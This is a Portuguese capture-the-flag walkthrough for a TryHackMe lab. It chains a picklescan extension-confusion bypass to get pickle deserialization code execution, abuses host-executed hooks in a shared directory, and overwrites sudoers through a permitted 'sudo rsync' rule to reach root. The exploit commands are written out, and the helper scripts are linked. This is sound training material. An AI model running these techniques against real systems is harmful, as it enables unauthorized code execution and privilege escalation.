# Dotwut's ModelForge

Guia da sala [Dotwut's ModelForge](https://tryhackme.com/room/dotwutsmodelforge). O caminho passa por desserialização insegura de modelos, execução de hooks no host e abuso de uma regra `sudo` para `rsync`. Use a Kali local conectada à VPN; inicie apenas a Lab Machine. Execute os comandos a partir da pasta deste guia dentro do repositório. As três respostas foram aceitas nesta sala.

## 1. Reconhecimento da aplicação

Abra `http://<IP>/` e inspecione o HTML, inclusive o comentário no fim do documento. Ele informa as versões do scanner e da aplicação. `robots.txt` e `openapi.json` mostram as rotas e o formato do upload. A publicação aceita artefatos serializados em Python e declara que os verifica com `picklescan` antes de carregar.

```bash
curl -s http://<IP>/robots.txt
curl -s http://<IP>/openapi.json
curl -s http://<IP>/ | tail -25
```

Compare a versão indicada no HTML com a [falha de confusão de extensão do PickleScan](https://github.com/advisories/GHSA-jgw4-cr84-mqxg): uma carga *pickle* comum nomeada com extensão de modelo PyTorch pode passar pela verificação e ser desserializada. O problema foi corrigido em versões posteriores do scanner.

### Tarefa 1, pergunta 1 - Deploy ModelForge

Inicie a Lab Machine e confirme que a aplicação responde em `http://<IP>/`. Esta etapa da sala só exige marcar a conclusão após abrir o serviço.

Resposta: Sem resposta; clique em **Mark as complete**.

## 2. Execução no contêiner

O auxiliar [`modelforge_probe.py`](scripts/modelforge_probe.py) cria uma classe cujo `__reduce__` devolve `eval` e um argumento. Ele serializa a classe com extensão `.bin` e a envia a `POST /api/models/upload` no campo multipart `file`. Para provar execução, use primeiro `id`:

```bash
python3 scripts/modelforge_probe.py <IP> id
```

A resposta deve mostrar `scan: clean` e `loaded_type` com `uid=1500(app)`. O mesmo campo permite ler a saída de um comando: a expressão desserializada cria uma classe dinâmica cujo nome é a saída de `os.popen`, e a API devolve esse nome em `loaded_type`.

```bash
python3 scripts/modelforge_probe.py <IP> 'pwd; ls -la'
python3 scripts/modelforge_probe.py <IP> 'cat /srv/app/flag1.txt'
```

O nome do arquivo enviado precisa usar a extensão que reproduz a falha; um `.pkl` malicioso é detectado pelo scanner. Execute a carga somente na Lab Machine desta sala.

### Tarefa 2, pergunta 1 - What is flag 1?

Execute `modelforge_probe.py` com `cat /srv/app/flag1.txt` conforme o bloco acima. A flag aparece em `loaded_type`; confirme antes que `id` retornou `uid=1500(app)`.

Resposta: `THM{p1c...}`

## 3. Saída do contêiner

Leia `registry/notes.txt`. Ela explica que um serviço de validação no host executa scripts colocados no diretório `registry/hooks`, compartilhado com o contêiner. O auxiliar de enumeração escreve a identidade do processo, a regra `sudo` e os caminhos de provas em `registry/host_check.txt`:

```bash
python3 scripts/modelforge_probe.py <IP> 'cat /srv/app/registry/notes.txt'
python3 scripts/modelforge_probe.py <IP> \
  --write-file scripts/modelforge_host_enum.sh \
  --target-path /srv/app/registry/hooks/enum.sh
python3 scripts/modelforge_probe.py <IP> 'cat /srv/app/registry/host_check.txt'
```

`host_check.txt` deve mostrar `uid=1500(modelsvc)` e `/home/modelsvc/flag2.txt`. Para obter a segunda resposta, envie outro hook e leia o arquivo que ele gerou:

```bash
python3 scripts/modelforge_probe.py <IP> \
  --write-file scripts/modelforge_host_flag2.sh \
  --target-path /srv/app/registry/hooks/flag2.sh
python3 scripts/modelforge_probe.py <IP> 'cat /srv/app/registry/flag2_output.txt'
```

### Tarefa 3, pergunta 1 - What is flag 2?

Após enviar `modelforge_host_flag2.sh`, leia `flag2_output.txt` pelo comando acima. A saída deve vir do hook no host com identidade `modelsvc`, não do processo `app` do contêiner.

Resposta: `THM{h0s...}`

## 4. Escalada para root

O resultado de `sudo -n -l` mostra a regra `NOPASSWD` para `/usr/bin/rsync -rlptD /opt/modelforge/shared-registry/etc/ /etc/`. Prepare no registro compartilhado o arquivo `etc/sudoers.d/modelsvc` com permissão `0440`; o [arquivo auxiliar](scripts/modelforge_modelsvc_sudoers) concede `NOPASSWD: ALL` ao usuário de serviço deste laboratório. O hook de root executa o `rsync` com **exatamente** os argumentos autorizados, verifica `sudo -n -l` e lê `/root/flag3.txt`.

```bash
python3 scripts/modelforge_probe.py <IP> \
  --write-file scripts/modelforge_modelsvc_sudoers \
  --target-path /srv/app/registry/etc/sudoers.d/modelsvc --mode 440
python3 scripts/modelforge_probe.py <IP> \
  --write-file scripts/modelforge_host_root.sh \
  --target-path /srv/app/registry/hooks/root.sh
python3 scripts/modelforge_probe.py <IP> 'cat /srv/app/registry/root_check.txt'
```

O problema é a combinação de um diretório gravável pelo usuário menos privilegiado com uma cópia privilegiada para `/etc/`. Se a saída ainda não estiver pronta, espere a execução assíncrona do hook e consulte o mesmo arquivo novamente. Finalize a sala após validar as três provas e encerre a Lab Machine.

### Tarefa 4, pergunta 1 - What is flag 3?

Leia `root_check.txt` depois que o hook tiver concluído o `rsync`. Confirme na saída que a regra de sudo ampliada foi aplicada e que a leitura de `/root/flag3.txt` ocorreu como root; copie somente a flag.

Resposta: `THM{rsy...}`

[Voltar ao índice](README.md)

## Arquivos auxiliares

- [modelforge_probe.py](scripts/modelforge_probe.py) - serializa a prova em `.bin`, envia o upload e mostra a saída devolvida pela API; também copia os arquivos auxiliares para o registro.
- [modelforge_host_enum.sh](scripts/modelforge_host_enum.sh) - enumera identidade, regra `sudo` e caminhos de provas no host.
- [modelforge_host_flag2.sh](scripts/modelforge_host_flag2.sh) - lê a prova do usuário de serviço no host e grava a saída no registro compartilhado.
- [modelforge_modelsvc_sudoers](scripts/modelforge_modelsvc_sudoers) - regra temporária de `sudoers` usada exclusivamente na Lab Machine.
- [modelforge_host_root.sh](scripts/modelforge_host_root.sh) - executa o `rsync` autorizado, confirma o novo privilégio e lê a prova de root.
